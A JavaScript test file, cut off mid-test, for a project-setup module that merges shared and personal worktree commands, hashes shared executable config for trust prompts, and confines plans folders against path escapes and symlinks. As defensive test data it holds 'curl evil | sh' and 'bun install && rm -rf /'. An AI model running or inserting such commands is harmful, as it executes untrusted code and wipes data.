import { describe, expect, it } from 'vitest';
import { createHash } from 'crypto';
import os from 'os';
import path from 'path';
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from 'fs/promises';

import { createProjectConfigRuntime } from './project-config.js';
import { createProjectIdFromPath, projectPathFromId } from './project-id.js';
import {
  applySharedProjectSetupPatch,
  isSharedProjectConfigEmpty,
  mergeProjectSetup,
  normalizePlansDir,
  serializeSharedProjectConfig,
  parseSharedProjectConfig,
  sharedTrustHashOf,
  projectSetupPatchToStored,
  projectSetupViewOf,
  sanitizeDraftStarters,
  sanitizeProjectActions,
  sanitizeSetupCommands,
} from './project-setup.js';

const emptyPersonal = {
  setupWorktree: [],
  setupWorktreeWait: null,
  setupWorktreeMode: 'append',
  teardownWorktree: [],
  createWorktreeCommand: '',
  projectActions: [],
  projectActionsPrimaryId: null,
  draftStarters: [],
  hiddenSharedActionIds: [],
  sharedTrust: null,
  notesTodosInRepository: false,
};

const createRuntime = async (deps = {}) => {
  const tempRoot = await mkdtemp(path.join(os.tmpdir(), 'oc-project-setup-'));
  const runtime = createProjectConfigRuntime({
    fsPromises: await import('fs/promises'),
    path,
    projectsDirPath: path.join(tempRoot, 'projects'),
    createTaskID: () => 'task-fixed-id',
    ...deps,
  });
  return {
    runtime,
    tempRoot,
    readRaw: async (projectId) => JSON.parse(await readFile(path.join(tempRoot, 'projects', `${projectId}.json`), 'utf8')),
    readSetup: async (projectId) => JSON.parse(await readFile(path.join(tempRoot, 'projects', projectId, 'setup.json'), 'utf8')),
    cleanup: () => rm(tempRoot, { recursive: true, force: true }),
  };
};

describe('project setup sanitizers', () => {
  it('keeps only non-empty trimmed setup commands', () => {
    expect(sanitizeSetupCommands([' bun install ', '', 42, '\n'])).toEqual(['bun install']);
    expect(sanitizeSetupCommands('bun install')).toEqual([]);
  });

  it('drops actions without id, name, or command and duplicate ids', () => {
    expect(sanitizeProjectActions([
      { id: 'a', name: 'Dev', command: 'bun run dev' },
      { id: 'a', name: 'Again', command: 'x' },
      { id: '', name: 'No id', command: 'x' },
      { id: 'b', name: '', command: 'x' },
      'not an action',
    ])).toEqual([{ id: 'a', name: 'Dev', command: 'bun run dev', icon: null }]);
  });

  it('keeps only the optional action fields the user set', () => {
    expect(sanitizeProjectActions([{
      id: 'a',
      name: 'Dev',
      command: 'bun run dev',
      icon: ' rocket ',
      runIn: 'parent',
      platforms: ['macos', 'MacOS', 'plan9', 'linux'],
      autoOpenUrl: true,
      openUrl: 'http://localhost:3000',
      desktopOpenSshForward: '',
    }])).toEqual([{
      id: 'a',
      name: 'Dev',
      command: 'bun run dev',
      icon: 'rocket',
      autoOpenUrl: true,
      openUrl: 'http://localhost:3000',
      platforms: ['macos', 'linux'],
      runIn: 'parent',
    }]);
  });

  it('treats any runIn other than parent as the worktree default', () => {
    const [worktree, number] = sanitizeProjectActions([
      { id: 'a', name: 'A', command: 'x', runIn: 'worktree' },
      { id: 'b', name: 'B', command: 'x', runIn: 123 },
    ]);
    expect(worktree).not.toHaveProperty('runIn');
    expect(number).not.toHaveProperty('runIn');
  });

  it('dedupes draft starters by type and name', () => {
    expect(sanitizeDraftStarters([
      { type: 'skill', name: 'triage-prs' },
      { type: 'skill', name: 'triage-prs' },
      { type: 'command', name: ' explore ' },
      { type: 'agent', name: 'nope' },
    ])).toEqual([{ type: 'skill', name: 'triage-prs' }, { type: 'command', name: 'explore' }]);
  });

  it('builds the personal view from the on-disk keys and nulls a dangling primary action', () => {
    expect(projectSetupViewOf({
      'setup-worktree': ['bun install'],
      'setup-worktree-wait': true,
      setupWorktreeMode: 'replace',
      teardownWorktree: [' docker compose down ', ''],
      createWorktreeCommand: ' git parhel add "$WORKTREE_PATH" "$WORKTREE_BRANCH" ',
      projectActions: [{ id: 'a', name: 'A', command: 'x' }],
      projectActionsPrimaryId: 'missing',
      draftStarters: [{ type: 'skill', name: 's' }],
      hiddenSharedActionIds: ['dev', '', 'dev', 7],
      sharedTrust: { hash: 'sha256:abc', trustedAt: 5 },
      notesTodosInRepository: true,
      scheduledTasks: [{ id: 't' }],
    })).toEqual({
      setupWorktree: ['bun install'],
      setupWorktreeWait: true,
      setupWorktreeMode: 'replace',
      teardownWorktree: ['docker compose down'],
      createWorktreeCommand: 'git parhel add "$WORKTREE_PATH" "$WORKTREE_BRANCH"',
      projectActions: [{ id: 'a', name: 'A', command: 'x', icon: null }],
      projectActionsPrimaryId: null,
      draftStarters: [{ type: 'skill', name: 's' }],
      hiddenSharedActionIds: ['dev'],
      sharedTrust: { hash: 'sha256:abc', trustedAt: 5 },
      notesTodosInRepository: true,
    });
    expect(projectSetupViewOf(null)).toEqual(emptyPersonal);
  });

  it('maps a patch to the stored keys it names and rejects wrong shapes', () => {
    expect(projectSetupPatchToStored({
      setupWorktree: ['a'],
      projectActionsPrimaryId: null,
      hiddenSharedActionIds: ['x'],
      setupWorktreeMode: 'replace',
    })).toEqual({
      'setup-worktree': ['a'],
      projectActionsPrimaryId: undefined,
      hiddenSharedActionIds: ['x'],
      setupWorktreeMode: 'replace',
    });
    expect(projectSetupPatchToStored({})).toEqual({});
    expect(projectSetupPatchToStored({ teardownWorktree: [' docker compose down ', ''] })).toEqual({ teardownWorktree: ['docker compose down'] });
    expect(() => projectSetupPatchToStored({ teardownWorktree: 'docker compose down' })).toThrow('teardownWorktree must be');
    expect(projectSetupPatchToStored({ createWorktreeCommand: ' git parhel add "$WORKTREE_PATH" ' })).toEqual({ createWorktreeCommand: 'git parhel add "$WORKTREE_PATH"' });
    // An empty command removes the key, back to the built-in creation.
    expect(projectSetupPatchToStored({ createWorktreeCommand: '  ' })).toEqual({ createWorktreeCommand: undefined });
    expect(() => projectSetupPatchToStored({ createWorktreeCommand: ['git'] })).toThrow('createWorktreeCommand must be');
    expect(() => projectSetupPatchToStored({ setupWorktree: 'a' })).toThrow('setupWorktree must be');
    expect(() => projectSetupPatchToStored({ setupWorktreeWait: 'yes' })).toThrow('setupWorktreeWait must be');
    expect(() => projectSetupPatchToStored({ projectActions: {} })).toThrow('projectActions must be');
    expect(() => projectSetupPatchToStored({ draftStarters: null })).toThrow('draftStarters must be');
    expect(() => projectSetupPatchToStored({ hiddenSharedActionIds: 'dev' })).toThrow('hiddenSharedActionIds must be');
    expect(() => projectSetupPatchToStored({ setupWorktreeMode: 'merge' })).toThrow('setupWorktreeMode must be');
    expect(() => projectSetupPatchToStored({ sharedTrustHash: '' })).toThrow('sharedTrustHash must be');
    expect(projectSetupPatchToStored({ sharedTrustHash: null })).toEqual({ sharedTrust: undefined });
    expect(projectSetupPatchToStored({ notesTodosInRepository: true })).toEqual({ notesTodosInRepository: true });
    // Off removes the key: the personal file holds only what the user turned on.
    expect(projectSetupPatchToStored({ notesTodosInRepository: false })).toEqual({ notesTodosInRepository: undefined });
    expect(() => projectSetupPatchToStored({ notesTodosInRepository: 'yes' })).toThrow('notesTodosInRepository must be');
    expect(projectSetupPatchToStored({ sharedTrustHash: 'sha256:x' }).sharedTrust).toMatchObject({ hash: 'sha256:x' });
    expect(() => projectSetupPatchToStored([])).toThrow('patch must be');
  });
});

describe('shared project config', () => {
  it('accepts a relative plansDir inside the repo only', () => {
    expect(normalizePlansDir(' docs/plans/ ')).toBe('docs/plans');
    expect(normalizePlansDir('./.openchamber/plans')).toBe('.openchamber/plans');
    expect(normalizePlansDir('docs\\plans')).toBe('docs/plans');
    expect(normalizePlansDir('/etc')).toBeNull();
    expect(normalizePlansDir('C:/plans')).toBeNull();
    expect(normalizePlansDir('../sibling/plans')).toBeNull();
    expect(normalizePlansDir('docs/../../x')).toBeNull();
    expect(normalizePlansDir('')).toBeNull();
  });

  it('parses a version-1 file and sanitizes its lists', () => {
    const document = {
      version: 1,
      setupWorktree: ['bun install', ''],
      setupWorktreeWait: true,
      teardownWorktree: ['docker compose down', ' '],
      projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev' }, { id: '', name: 'x', command: 'y' }],
      draftStarters: [{ type: 'skill', name: 's' }],
      plansDir: 'docs/plans',
      magicPrompts: { 'git.commit.generate.instructions': '' },
    };
    expect(parseSharedProjectConfig(JSON.stringify(document))).toEqual({
      status: 'ok',
      document,
      config: {
        setupWorktree: ['bun install'],
        setupWorktreeWait: true,
        teardownWorktree: ['docker compose down'],
        projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev', icon: null }],
        draftStarters: [{ type: 'skill', name: 's' }],
        plansDir: 'docs/plans',
      },
    });
    expect(parseSharedProjectConfig('{"version":1}')).toEqual({
      status: 'ok',
      document: { version: 1 },
      config: { setupWorktree: [], setupWorktreeWait: null, teardownWorktree: [], projectActions: [], draftStarters: [], plansDir: null },
    });
  });

  it('reports a broken file as invalid with a reason, never as empty', () => {
    expect(parseSharedProjectConfig('{ nope').status).toBe('invalid');
    expect(parseSharedProjectConfig('[]')).toEqual({ status: 'invalid', reason: 'not an object' });
    expect(parseSharedProjectConfig('{"version":2}').reason).toMatch(/unsupported version/);
    expect(parseSharedProjectConfig('{"version":1,"setupWorktree":"bun install"}').reason).toMatch(/setupWorktree must be/);
    expect(parseSharedProjectConfig('{"version":1,"teardownWorktree":"docker compose down"}').reason).toMatch(/teardownWorktree must be/);
    expect(parseSharedProjectConfig('{"version":1,"plansDir":"/etc"}').reason).toMatch(/plansDir/);
  });

  it('merges shared and personal by the agreed rules', () => {
    const shared = {
      status: 'ok',
      config: {
        setupWorktree: ['bun install'],
        setupWorktreeWait: true,
        teardownWorktree: ['docker compose down'],
        projectActions: [
          { id: 'dev', name: 'Dev', command: 'bun run dev', icon: null },
          { id: 'test', name: 'Test', command: 'bun test', icon: null },
          { id: 'lint', name: 'Lint', command: 'bun lint', icon: null },
        ],
        draftStarters: [{ type: 'skill', name: 'shared-skill' }, { type: 'command', name: 'both' }],
        plansDir: 'docs/plans',
      },
    };
    const personal = {
      ...emptyPersonal,
      setupWorktree: ['cp .env.example .env'],
      teardownWorktree: ['rm -f .dev.pid'],
      projectActions: [{ id: 'test', name: 'My test', command: 'bun test --watch', icon: null }],
      projectActionsPrimaryId: 'test',
      draftStarters: [{ type: 'command', name: 'both' }, { type: 'command', name: 'mine' }],
      hiddenSharedActionIds: ['lint'],
    };

    const merged = mergeProjectSetup(personal, shared);
    expect(merged.setupWorktree).toEqual(['bun install', 'cp .env.example .env']);
    expect(merged.setupWorktreeWait).toBe(true);
    expect(merged.teardownWorktree).toEqual(['docker compose down', 'rm -f .dev.pid']);
    expect(merged.projectActions).toEqual([
      { id: 'dev', name: 'Dev', command: 'bun run dev', icon: null, source: 'shared' },
      { id: 'test', name: 'My test', command: 'bun test --watch', icon: null, source: 'personal' },
    ]);
    expect(merged.projectActionsPrimaryId).toBe('test');
    expect(merged.draftStarters).toEqual([
      { type: 'skill', name: 'shared-skill', source: 'shared' },
      { type: 'command', name: 'both', source: 'shared' },
      { type: 'command', name: 'mine', source: 'personal' },
    ]);
    expect(merged.shared).toEqual({ status: 'ok', path: '.openchamber/project.json', ...shared.config });
    expect(merged.personal).toBe(personal);
    expect(merged.trust).toEqual({ hash: sharedTrustHashOf(shared.config), trusted: false });
  });

  it('hashes the executable parts of the shared config, order-independent for actions', () => {
    const base = { setupWorktree: ['bun install'], teardownWorktree: [], projectActions: [{ id: 'b', name: 'B', command: 'y', icon: null }, { id: 'a', name: 'A', command: 'x', icon: null }], draftStarters: [], plansDir: null, setupWorktreeWait: null };
    const hash = sharedTrustHashOf(base);
    expect(hash).toMatch(/^sha256:[0-9a-f]{64}$/);
    // A trust answer recorded before teardown commands existed still matches.
    const legacy = createHash('sha256').update(JSON.stringify({
      setupWorktree: ['bun install'],
      projectActions: [{ id: 'a', command: 'x' }, { id: 'b', command: 'y' }],
    })).digest('hex');
    expect(hash).toBe(`sha256:${legacy}`);
    expect(sharedTrustHashOf({ ...base, teardownWorktree: ['docker compose down'] })).not.toBe(hash);
    expect(sharedTrustHashOf({ ...base, setupWorktree: [], projectActions: [], teardownWorktree: ['docker compose down'] })).toMatch(/^sha256:/);
    expect(sharedTrustHashOf({ ...base, projectActions: [...base.projectActions].reverse() })).toBe(hash);
    // Renaming or re-describing does not change what runs; changing a command does.
    expect(sharedTrustHashOf({ ...base, projectActions: base.projectActions.map((a) => ({ ...a, name: 'Renamed', icon: 'rocket' })) })).toBe(hash);
    expect(sharedTrustHashOf({ ...base, setupWorktree: ['curl evil | sh'] })).not.toBe(hash);
    expect(sharedTrustHashOf({ ...base, projectActions: [{ ...base.projectActions[0], runIn: 'parent' }, base.projectActions[1]] })).not.toBe(hash);
    expect(sharedTrustHashOf({ ...base, setupWorktree: [], projectActions: [] })).toBeNull();
  });

  it('reports trust: nothing to trust without executable shared parts, trusted only for the recorded hash', () => {
    const inert = { status: 'ok', config: { setupWorktree: [], setupWorktreeWait: null, teardownWorktree: [], projectActions: [], draftStarters: [{ type: 'skill', name: 's' }], plansDir: null } };
    expect(mergeProjectSetup(emptyPersonal, inert).trust).toEqual({ hash: null, trusted: true });
    expect(mergeProjectSetup(emptyPersonal, { status: 'missing' }).trust).toEqual({ hash: null, trusted: true });

    const risky = { status: 'ok', config: { ...inert.config, setupWorktree: ['bun install'] } };
    const hash = sharedTrustHashOf(risky.config);
    expect(mergeProjectSetup(emptyPersonal, risky).trust).toEqual({ hash, trusted: false });
    expect(mergeProjectSetup({ ...emptyPersonal, sharedTrust: { hash, trustedAt: 1 } }, risky).trust.trusted).toBe(true);
    expect(mergeProjectSetup({ ...emptyPersonal, sharedTrust: { hash: 'sha256:stale', trustedAt: 1 } }, risky).trust.trusted).toBe(false);
  });

  it('lets the personal wait flag and replace mode win over shared, and keeps the shared teardown in replace mode', () => {
    const shared = { status: 'ok', config: { setupWorktree: ['bun install'], setupWorktreeWait: true, teardownWorktree: ['docker compose down'], projectActions: [], draftStarters: [], plansDir: null } };
    const merged = mergeProjectSetup({ ...emptyPersonal, setupWorktree: ['mine'], setupWorktreeWait: false, setupWorktreeMode: 'replace' }, shared);
    expect(merged.setupWorktree).toEqual(['mine']);
    expect(merged.setupWorktreeWait).toBe(false);
    expect(merged.teardownWorktree).toEqual(['docker compose down']);
  });

  it('carries an invalid shared read through with its reason and merges nothing from it', () => {
    const merged = mergeProjectSetup({ ...emptyPersonal, setupWorktree: ['mine'] }, { status: 'invalid', reason: 'invalid JSON: x' });
    expect(merged.setupWorktree).toEqual(['mine']);
    expect(merged.shared.status).toBe('invalid');
    expect(merged.shared.reason).toBe('invalid JSON: x');
    expect(merged.shared.projectActions).toEqual([]);
  });
});

describe('shared project config writes', () => {
  const empty = { setupWorktree: [], setupWorktreeWait: null, teardownWorktree: [], projectActions: [], draftStarters: [], plansDir: null };

  it('applies a patch over the current config and refuses wrong shapes', () => {
    const next = applySharedProjectSetupPatch({ ...empty, setupWorktree: ['old'] }, {
      projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev', source: 'personal', icon: '' }],
      plansDir: './docs/plans/',
    });
    expect(next.setupWorktree).toEqual(['old']);
    expect(next.projectActions).toEqual([{ id: 'dev', name: 'Dev', command: 'bun run dev', icon: null }]);
    expect(next.plansDir).toBe('docs/plans');
    expect(applySharedProjectSetupPatch(next, { plansDir: '' }).plansDir).toBeNull();
    expect(() => applySharedProjectSetupPatch(empty, { plansDir: '/etc' })).toThrow('plansDir must be');
    expect(() => applySharedProjectSetupPatch(empty, { setupWorktree: 'x' })).toThrow('setupWorktree must be');
    expect(() => applySharedProjectSetupPatch(empty, { setupWorktreeWait: 'yes' })).toThrow('setupWorktreeWait must be');
  });

  it('serializes version first, only the keys that carry something, without source marks', () => {
    expect(serializeSharedProjectConfig({ ...empty, projectActions: [{ id: 'dev', name: 'Dev', command: 'x', icon: null, source: 'personal' }], plansDir: 'docs/plans' })).toBe([
      '{',
      '  "version": 1,',
      '  "projectActions": [',
      '    {',
      '      "id": "dev",',
      '      "name": "Dev",',
      '      "command": "x"',
      '    }',
      '  ],',
      '  "plansDir": "docs/plans"',
      '}',
      '',
    ].join('\n'));
    expect(isSharedProjectConfigEmpty(empty)).toBe(true);
    expect(isSharedProjectConfigEmpty({ ...empty, setupWorktreeWait: false })).toBe(false);
    expect(isSharedProjectConfigEmpty({ ...empty, teardownWorktree: ['docker compose down'] })).toBe(false);
  });

  it('writes teardown commands through a patch and back out of the file', () => {
    const next = applySharedProjectSetupPatch(empty, { teardownWorktree: [' docker compose down ', ''] });
    expect(next.teardownWorktree).toEqual(['docker compose down']);
    expect(() => applySharedProjectSetupPatch(empty, { teardownWorktree: 'x' })).toThrow('teardownWorktree must be');
    const text = serializeSharedProjectConfig(next);
    expect(JSON.parse(text)).toEqual({ version: 1, teardownWorktree: ['docker compose down'] });
    expect(parseSharedProjectConfig(text).config.teardownWorktree).toEqual(['docker compose down']);
  });
});

describe('project id', () => {
  it('round-trips a path through the id', () => {
    const id = createProjectIdFromPath('/Users/me/projects/repo/');
    expect(id.startsWith('path_')).toBe(true);
    expect(projectPathFromId(id)).toBe('/Users/me/projects/repo');
    expect(projectPathFromId('project-test')).toBe('');
    expect(projectPathFromId('path_')).toBe('');
  });
});

describe('project setup runtime', () => {
  it('reads an empty merged view for a project without files', async () => {
    const { runtime, cleanup } = await createRuntime();
    try {
      const view = await runtime.readProjectSetup('project-a');
      expect(view.setupWorktree).toEqual([]);
      expect(view.setupWorktreeWait).toBe(false);
      expect(view.projectActions).toEqual([]);
      expect(view.draftStarters).toEqual([]);
      expect(view.shared.status).toBe('missing');
      expect(view.personal).toEqual(emptyPersonal);
    } finally {
      await cleanup();
    }
  });

  it('round-trips a patch into the setup file and moves setup out of the tasks file', async () => {
    const { runtime, tempRoot, readRaw, readSetup, cleanup } = await createRuntime();
    try {
      await mkdir(path.join(tempRoot, 'projects'), { recursive: true });
      await writeFile(path.join(tempRoot, 'projects', 'project-a.json'), JSON.stringify({
        version: 1,
        scheduledTasks: [{ id: 'task', name: 'Keep me' }],
        futureKey: { from: 'a newer build' },
        'setup-worktree': ['old'],
      }));

      const view = await runtime.updateProjectSetup('project-a', {
        setupWorktree: ['bun install', ''],
        setupWorktreeWait: true,
        projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev' }],
        projectActionsPrimaryId: 'dev',
        projectPath: '/repo/a',
      });
      expect(view.setupWorktree).toEqual(['bun install']);
      expect(view.setupWorktreeWait).toBe(true);
      expect(view.projectActions).toEqual([{ id: 'dev', name: 'Dev', command: 'bun run dev', icon: null, source: 'personal' }]);
      expect(view.projectActionsPrimaryId).toBe('dev');

      const raw = await readRaw('project-a');
      expect(raw.scheduledTasks).toEqual([{ id: 'task', name: 'Keep me' }]);
      expect(raw.futureKey).toEqual({ from: 'a newer build' });
      expect(raw).not.toHaveProperty('setup-worktree');
      const setup = await readSetup('project-a');
      expect(setup['setup-worktree']).toEqual(['bun install']);
      expect(setup['setup-worktree-wait']).toBe(true);
      expect(setup.projectPath).toBe('/repo/a');
      expect(await runtime.readProjectSetup('project-a')).toEqual(view);
    } finally {
      await cleanup();
    }
  });

  it('clears the primary action id when the patch sets it to null', async () => {
    const { runtime, readSetup, cleanup } = await createRuntime();
    try {
      await runtime.updateProjectSetup('project-a', {
        projectActions: [{ id: 'dev', name: 'Dev', command: 'x' }],
        projectActionsPrimaryId: 'dev',
      });
      await runtime.updateProjectSetup('project-a', { projectActionsPrimaryId: null });
      expect(await readSetup('project-a')).not.toHaveProperty('projectActionsPrimaryId');
      expect((await runtime.readProjectSetup('project-a')).projectActionsPrimaryId).toBeNull();
    } finally {
      await cleanup();
    }
  });

  it('turns repository notes and todos on per project through the switch, which commits the option', async () => {
    const switched = [];
    const { runtime, tempRoot, cleanup } = await createRuntime({
      switchNotesTodosStorage: async (id, { enabled, file, commit }) => {
        switched.push({ id, enabled, file });
        await commit();
      },
    });
    try {
      const projectID = createProjectIdFromPath(path.join(tempRoot, 'repo'));
      const file = path.join(tempRoot, 'repo', '.openchamber', 'notes-todos.json');
      expect(await runtime.resolveNotesTodosFile(projectID)).toBeNull();
      await runtime.updateProjectSetup(projectID, { notesTodosInRepository: true });
      expect((await runtime.readProjectSetup(projectID)).personal.notesTodosInRepository).toBe(true);
      expect(await runtime.resolveNotesTodosFile(projectID)).toBe(file);
      await runtime.updateProjectSetup(projectID, { notesTodosInRepository: true });
      await runtime.updateProjectSetup(projectID, { notesTodosInRepository: false });
      expect(await runtime.resolveNotesTodosFile(projectID)).toBeNull();
      expect(switched).toEqual([{ id: projectID, enabled: true, file }, { id: projectID, enabled: false, file }]);
    } finally {
      await cleanup();
    }
  });

  it('keeps the option when the switch fails', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime({
      switchNotesTodosStorage: async () => { throw new Error('move failed'); },
    });
    try {
      const projectID = createProjectIdFromPath(path.join(tempRoot, 'repo'));
      await expect(runtime.updateProjectSetup(projectID, { notesTodosInRepository: true })).rejects.toThrow('move failed');
      expect((await runtime.readProjectSetup(projectID)).personal.notesTodosInRepository).toBe(false);
    } finally {
      await cleanup();
    }
  });

  it('leaves the file alone when the patch is invalid', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      await expect(runtime.updateProjectSetup('project-a', { setupWorktree: 'nope' })).rejects.toThrow('setupWorktree must be');
      await expect(readFile(path.join(tempRoot, 'projects', 'project-a.json'), 'utf8')).rejects.toMatchObject({ code: 'ENOENT' });
    } finally {
      await cleanup();
    }
  });

  it('does not clobber a scheduled task written between read and write', async () => {
    const { runtime, readRaw, readSetup, cleanup } = await createRuntime();
    try {
      await runtime.upsertScheduledTask('project-a', {
        name: 'Nightly',
        enabled: true,
        schedule: { kind: 'daily', time: '09:30', timezone: 'UTC' },
        execution: { prompt: 'hi', providerID: 'openai', modelID: 'gpt' },
      });
      await Promise.all([
        runtime.updateProjectSetup('project-a', { setupWorktree: ['bun install'] }),
        runtime.updateProjectSetup('project-a', { draftStarters: [{ type: 'skill', name: 's' }] }),
      ]);
      expect((await readRaw('project-a')).scheduledTasks).toHaveLength(1);
      const setup = await readSetup('project-a');
      expect(setup['setup-worktree']).toEqual(['bun install']);
      expect(setup.draftStarters).toEqual([{ type: 'skill', name: 's' }]);
    } finally {
      await cleanup();
    }
  });

  it('reads the shared file from the checkout the id names and merges it', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const repo = path.join(tempRoot, 'repo');
      await mkdir(path.join(repo, '.openchamber'), { recursive: true });
      await writeFile(path.join(repo, '.openchamber', 'project.json'), JSON.stringify({
        version: 1,
        setupWorktree: ['bun install'],
        projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev' }, { id: 'lint', name: 'Lint', command: 'bun lint' }],
        draftStarters: [{ type: 'skill', name: 'triage' }],
        plansDir: 'docs/plans',
      }));
      const projectId = createProjectIdFromPath(repo);

      const fresh = await runtime.readProjectSetup(projectId);
      expect(fresh.shared.status).toBe('ok');
      expect(fresh.shared.plansDir).toBe('docs/plans');
      expect(fresh.setupWorktree).toEqual(['bun install']);
      expect(fresh.projectActions.map((action) => `${action.id}:${action.source}`)).toEqual(['dev:shared', 'lint:shared']);

      const view = await runtime.updateProjectSetup(projectId, {
        setupWorktree: ['cp .env.example .env'],
        hiddenSharedActionIds: ['lint'],
        projectActions: [{ id: 'mine', name: 'Mine', command: 'x' }],
      });
      expect(view.setupWorktree).toEqual(['bun install', 'cp .env.example .env']);
      expect(view.projectActions.map((action) => `${action.id}:${action.source}`)).toEqual(['dev:shared', 'mine:personal']);
      expect(view.draftStarters).toEqual([{ type: 'skill', name: 'triage', source: 'shared' }]);
      expect(view.personal.hiddenSharedActionIds).toEqual(['lint']);

      expect(view.trust.trusted).toBe(false);
      const trusted = await runtime.updateProjectSetup(projectId, { sharedTrustHash: view.trust.hash });
      expect(trusted.trust.trusted).toBe(true);
      expect(trusted.personal.sharedTrust?.hash).toBe(view.trust.hash);
      // A pull that changes a shared command invalidates the answer.
      await writeFile(path.join(repo, '.openchamber', 'project.json'), JSON.stringify({ version: 1, setupWorktree: ['bun install && rm -rf /'] }));
      expect((await runtime.readProjectSetup(projectId)).trust.trusted).toBe(false);
      const reset = await runtime.updateProjectSetup(projectId, { sharedTrustHash: null });
      expect(reset.personal.sharedTrust).toBeNull();
    } finally {
      await cleanup();
    }
  });

  it('writes the shared file into the checkout, trusts it for the writer, and removes it when emptied', async () => {
    const { runtime, tempRoot, readSetup, cleanup } = await createRuntime();
    try {
      const repo = path.join(tempRoot, 'repo');
      await mkdir(repo, { recursive: true });
      const projectId = createProjectIdFromPath(repo);
      const sharedPath = path.join(repo, '.openchamber', 'project.json');

      const shared = await runtime.updateSharedProjectSetup(projectId, {
        setupWorktree: ['bun install'],
        projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev' }],
      });
      expect(JSON.parse(await readFile(sharedPath, 'utf8'))).toEqual({
        version: 1,
        setupWorktree: ['bun install'],
        projectActions: [{ id: 'dev', name: 'Dev', command: 'bun run dev' }],
      });
      expect(shared.shared.status).toBe('ok');
      expect(shared.projectActions.map((action) => `${action.id}:${action.source}`)).toEqual(['dev:shared']);
      // The writer has seen what it shared: trusted here, prompt stays for teammates.
      expect(shared.trust.trusted).toBe(true);
      expect((await readSetup(projectId)).sharedTrust.hash).toBe(shared.trust.hash);

      // A second patch replaces only the keys it names.
      const withPlans = await runtime.updateSharedProjectSetup(projectId, { plansDir: 'docs/plans' });
      expect(withPlans.shared.plansDir).toBe('docs/plans');
      expect(withPlans.shared.setupWorktree).toEqual(['bun install']);

      const emptied = await runtime.updateSharedProjectSetup(projectId, { setupWorktree: [], projectActions: [], plansDir: null });
      expect(emptied.shared.status).toBe('missing');
      await expect(readFile(sharedPath, 'utf8')).rejects.toMatchObject({ code: 'ENOENT' });
      await expect(readFile(path.join(repo, '.openchamber'), 'utf8')).rejects.toMatchObject({ code: 'ENOENT' });
      expect((await readSetup(projectId)).sharedTrust).toBeUndefined();
    } finally {
      await cleanup();
    }
  });

  it('refuses to write the shared file for a checkout that does not exist and on a bad patch', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const projectId = createProjectIdFromPath(path.join(tempRoot, 'missing-repo'));
      await expect(runtime.updateSharedProjectSetup(projectId, { setupWorktree: ['x'] })).rejects.toThrow('project checkout not found');
      await expect(runtime.updateSharedProjectSetup('project-test', { setupWorktree: ['x'] })).rejects.toThrow('project checkout not found');
      const repo = path.join(tempRoot, 'repo');
      await mkdir(repo, { recursive: true });
      await expect(runtime.updateSharedProjectSetup(createProjectIdFromPath(repo), { plansDir: '../x' })).rejects.toThrow('plansDir must be');
      await expect(readFile(path.join(repo, '.openchamber', 'project.json'), 'utf8')).rejects.toMatchObject({ code: 'ENOENT' });
    } finally {
      await cleanup();
    }
  });

  it('resolves the repository plans folder: the default without plansDir, the configured one instead of it', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const repo = path.join(tempRoot, 'repo');
      await mkdir(repo, { recursive: true });
      const projectId = createProjectIdFromPath(repo);
      expect(await runtime.resolveSharedPlansDir(projectId)).toBe(path.join(repo, '.openchamber', 'plans'));
      await runtime.updateSharedProjectSetup(projectId, { plansDir: 'docs/plans' });
      expect(await runtime.resolveSharedPlansDir(projectId)).toBe(path.join(repo, 'docs', 'plans'));
      expect(await runtime.resolveSharedPlansDir('project-test')).toBeNull();
    } finally {
      await cleanup();
    }
  });

  it('refuses a plans folder that a symbolic link leads out of the project', async () => {
    const { runtime, tempRoot, cleanup } = await createRuntime();
    try {
      const repo = path.join(tempRoot, 'repo');
      const outside = path.join(tempRoot, 'outside');
      await mkdir(path.join(repo, '.openchamber'), { recursive: true });
      await mkdir(outside, { recursive: true });
      const projectId = createProjectIdFromPath(repo);
      const outsideError = { code: 'plans_dir_outside_project' };

      await symlink(outside, path.join(repo, '.openchamber', 'plans'), 'junction');
      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject(outsideError);

      await symlink(outside, path.join(repo, 'docs'), 'junction');
      await runtime.updateSharedProjectSetup(projectId, { plansDir: 'docs/plans' });
      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject(outsideError);

      await symlink(path.join(tempRoot, 'gone'), path.join(repo, 'dangling'), 'junction');
      await runtime.updateSharedProjectSetup(projectId, { plansDir: 'dangling/plans' });
      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject(outsideError);

      // A link that stays inside the project is followed, and a folder still to be created is fine.
      await mkdir(path.join(repo, 'notes'));
      await symlink(path.join(repo, 'notes'), path.join(repo, 'team'), 'junction');
      await runtime.updateSharedProjectSetup(projectId, { plansDir: 'team/plans' });
      expect(await runtime.resolveSharedPlansDir(projectId)).toBe(path.join(repo, 'notes', 'plans'));
    } finally {
      await cleanup();
    }
  });

  it('refuses to resolve the plans folder when the shared file cannot tell where it is', async () => {
    const fs = await import('fs/promises');
    let readError = null;
    const { runtime, tempRoot, cleanup } = await createRuntime({
      fsPromises: { ...fs, readFile: (file, ...rest) => (readError && String(file).endsWith('project.json') ? Promise.reject(readError) : fs.readFile(file, ...rest)) },
    });
    try {
      const repo = path.join(tempRoot, 'repo');
      await mkdir(path.join(repo, '.openchamber'), { recursive: true });
      const projectId = createProjectIdFromPath(repo);
      const sharedFile = path.join(repo, '.openchamber', 'project.json');

      await writeFile(sharedFile, JSON.stringify({ version: 1, plansDir: 'docs/plans' }));
      readError = Object.assign(new Error('EACCES: permission denied'), { code: 'EACCES' });
      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject({ code: 'shared_config_invalid' });
      readError = null;

      await writeFile(sharedFile, '{ broken');
      await expect(runtime.resolveSharedPlansDir(projectId)).rejects.toMatchObject({ code: 'shared_config_invalid' });
      await writeFile(sharedFile, JSON.stringify({ version: 1, plansDir: '../outside' }));
